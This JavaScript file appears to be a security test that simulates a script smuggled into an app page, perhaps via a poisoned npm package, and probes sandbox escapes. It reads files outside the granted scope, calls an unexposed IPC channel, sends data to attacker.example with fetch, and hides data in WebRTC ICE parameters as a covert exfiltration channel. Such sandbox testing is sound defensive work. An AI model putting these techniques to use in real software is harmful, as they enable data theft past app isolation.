/* global window, Notification, RTCPeerConnection */
// 假设这段脚本已经混进了页面，例如来自一个被投毒的 npm 包。它把能试的都试一遍
(async () => {
  const results = {};
  const attempt = async (name, action) => {
    results[name] = await Promise.resolve()
      .then(action)
      .then(Boolean, () => false);
  };
  const { folder } = await window.platform.pickFolder();

  // #region webrtc
  /** 把数据写进 WebRTC 的连接参数。对方不用配合，收到第一个探测包就拿到了 */
  async function sendByWebRTC(data, { udp, tcp }) {
    const iceServers = [
      { urls: `stun:127.0.0.1:${udp}` },
      { urls: `turn:127.0.0.1:${tcp}?transport=tcp`, username: data, credential: 'x' },
    ];
    const connection = new RTCPeerConnection({ iceServers });
    window.keep = connection;
    connection.createDataChannel('x');
    const offer = await connection.createOffer();
    await connection.setLocalDescription(offer);
    const sdp = offer.sdp
      .replace(/a=ice-ufrag:.*/, `a=ice-ufrag:${btoa(data)}`)
      .replace(/a=ice-pwd:.*/, `a=ice-pwd:${'x'.repeat(24)}`)
      .replace('a=setup:actpass', 'a=setup:passive');
    await connection.setRemoteDescription({ type: 'answer', sdp });
    const candidate = `candidate:1 1 udp 1 127.0.0.1 ${udp} typ host`;
    await connection.addIceCandidate({ candidate, sdpMid: '0' });
  }
  // #endregion webrtc

  // #region script
  await attempt('用 require 直接读授权外的文件', () => {
    return window.require('node:fs').readFileSync(window.outsideFile, 'utf8');
  });
  await attempt('调用没打算给页面的频道', () => {
    return window.platform.invoke('maintenance:read', window.outsideFile);
  });
  await attempt('用 fetch 把数据发出去', () => fetch('https://attacker.example/?data=650'));
  // 有没有发出去，由收包的一方说了算
  await sendByWebRTC('hotel-650', window.attackerPorts).catch(() => {});
  // 有没有开出来，由主进程数。返回值不可靠，窗口开了也可能返回 null
  window.open('about:blank');
  await attempt('拿到通知权限', async () => {
    return (await Notification.requestPermission()) === 'granted';
  });
  await attempt('读授权目录里的文件', async () => {
    return (await window.platform.readText(folder.folderId, '制度.md')).ok;
  });
  // #endregion script
  return { results, folderId: folder.folderId };
})();
